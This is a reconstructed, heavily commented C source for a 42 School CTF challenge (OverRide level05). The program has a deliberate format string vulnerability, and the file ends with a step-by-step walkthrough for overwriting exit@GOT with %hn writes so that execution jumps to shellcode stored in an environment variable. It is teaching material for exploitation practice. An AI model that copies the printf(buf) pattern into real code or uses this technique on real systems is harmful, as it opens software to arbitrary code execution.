/*
 * OverRide Level05 - Reconstructed Source Code
 * This is the reconstructed C source code for the level05 binary
 * from the OverRide series (42 School CTF)
 *
 * Key concepts demonstrated:
 * - Format string vulnerability (printf with user-controlled format string)
 * - Uppercase-to-lowercase transformation before printf
 * - exit() call instead of return (no saved EIP to overwrite)
 * - GOT (Global Offset Table) overwrite exploitation
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * Function: main
 * -------------
 * Entry point of the program.
 *
 * THE VULNERABILITY:
 *   printf(buf) is called with user-controlled input as the format string.
 *   This is a classic format string vulnerability.
 *
 * THE TRAP:
 *   The program calls exit(0) instead of returning.
 *   This means we cannot overwrite the saved return address (EIP).
 *   We must find another target: the GOT (Global Offset Table).
 *
 * THE TRANSFORMATION:
 *   Before printf, all uppercase letters (A-Z) are converted to lowercase.
 *   This prevents us from putting shellcode directly in the input buffer
 *   if the shellcode contains uppercase bytes.
 *
 * Flow:
 *   1. Read up to 100 bytes into buf using fgets
 *   2. Convert all uppercase letters to lowercase
 *   3. Call printf(buf) — FORMAT STRING BUG!
 *   4. Call exit(0) — program terminates
 */
int main() {
    char buf[100];  /* Buffer to store user input */
    int i;          /* Loop counter */

    /*
     * Read up to 100 bytes from stdin
     * fgets is safe — it prevents buffer overflow by limiting input size
     * So we CANNOT use a buffer overflow attack here
     */
    fgets(buf, 100, stdin);

    /*
     * Loop through the string and convert uppercase to lowercase
     * This is done by XORing with 0x20:
     *   'A' = 0x41, XOR 0x20 = 0x61 = 'a'
     *   'B' = 0x42, XOR 0x20 = 0x62 = 'b'
     *   ...and so on
     *
     * This transformation affects ANY byte in range 0x41-0x5A,
     * which could corrupt shellcode placed directly in the buffer.
     */
    for (i = 0; i < strlen(buf); i++) {
        /* If character is between 'A' (0x41) and 'Z' (0x5A) */
        if (buf[i] > 0x40 && buf[i] <= 0x5A) {
            /* Convert to lowercase by XORing with 0x20 */
            buf[i] = buf[i] ^ 0x20;
        }
    }

    /*
     * THE VULNERABILITY:
     * printf is called with buf directly as the format string.
     * If buf contains format specifiers like %x, %s, %n, %hn,
     * printf will interpret them and read/write memory!
     *
     * CORRECT code would be:
     *   printf("%s", buf);
     *
     * THE BUG is:
     *   printf(buf);
     *
     * This allows us to:
     *   - Read arbitrary memory with %s (reads string from pointer)
     *   - Read stack values with %x
     *   - Write arbitrary memory with %n or %hn
     */
    printf(buf);

    /*
     * THE PROBLEM FOR ATTACKERS:
     * exit(0) is called instead of returning from main.
     * This means there is NO saved return address on the stack
     * that we could overwrite to hijack execution.
     *
     * We must find another way to redirect execution.
     * The solution: overwrite the GOT (Global Offset Table) entry
     * for exit() so that when exit() is called, it jumps to our shellcode.
     */
    exit(0);
}

/*
 * ============================================================================
 * EXPLOITATION WALKTHROUGH
 * ============================================================================
 *
 * Goal: Redirect execution to our shellcode by overwriting exit@GOT
 *
 * Why not buffer overflow?
 *   - fgets(buf, 100, stdin) prevents overflow (buf is 100 bytes)
 *   - Even if we could overflow, exit() is called — no return address
 *
 * Why format string?
 *   - printf(buf) with user-controlled buf = format string vulnerability
 *   - We can read/write arbitrary memory using %x, %s, %n, %hn
 *
 * Why GOT overwrite?
 *   - exit() is called at the end, jumping through exit@GOT
 *   - Partial RELRO means GOT is writable
 *   - If we overwrite exit@GOT with shellcode address,
 *     exit() will jump to our shellcode instead
 *
 * Why shellcode in environment variable?
 *   - The program converts uppercase A-Z to lowercase
 *   - Shellcode in the input buffer would be corrupted
 *   - Environment variables bypass this transformation
 *
 * Step 1: Find format string offset
 *   (python -c 'print("aaaa %10$x")') | ./level05
 *   Output: aaaa 61616161
 *   -> Our buffer is at printf argument offset 10
 *
 * Step 2: Find exit@GOT address
 *   objdump -R ./level05 | grep exit
 *   Output: 080497e0 R_386_JUMP_SLOT exit
 *   -> exit@GOT = 0x080497e0
 *
 * Step 3: Verify arbitrary read
 *   Put an address on the stack, read with %11$s
 *   (python -c 'print("aaaa" + "\x88\xd6\xff\xff" + " ->%11$s")') | ./level05
 *   -> Confirms we control memory access
 *
 * Step 4: Set up shellcode in environment
 *   export SHELLCODE=`python -c "print '\x90'*100 + shellcode"`
 *
 * Step 5: Find shellcode address
 *   gdb ./level05 -> x/s *((char **)environ)
 *   Adjust for outside GDB (GDB adds env vars)
 *
 * Step 6: Build payload to overwrite exit@GOT
 *   [exit@GOT] + [exit@GOT+2] + [shellcode] + [format specifiers]
 *
 *   We write the address in two 16-bit parts using %hn:
 *   - Lower 16 bits -> 0x080497e0 (using %10$hn)
 *   - Upper 16 bits -> 0x080497e2 (using %11$hn)
 *
 * Step 7: Execute
 *   (python -c 'print(payload)'; cat) | ./level05
 *
 * Step 8: Profit
 *   exit() is called -> jumps to our shellcode -> SHELL!
 *
 * ============================================================================
 */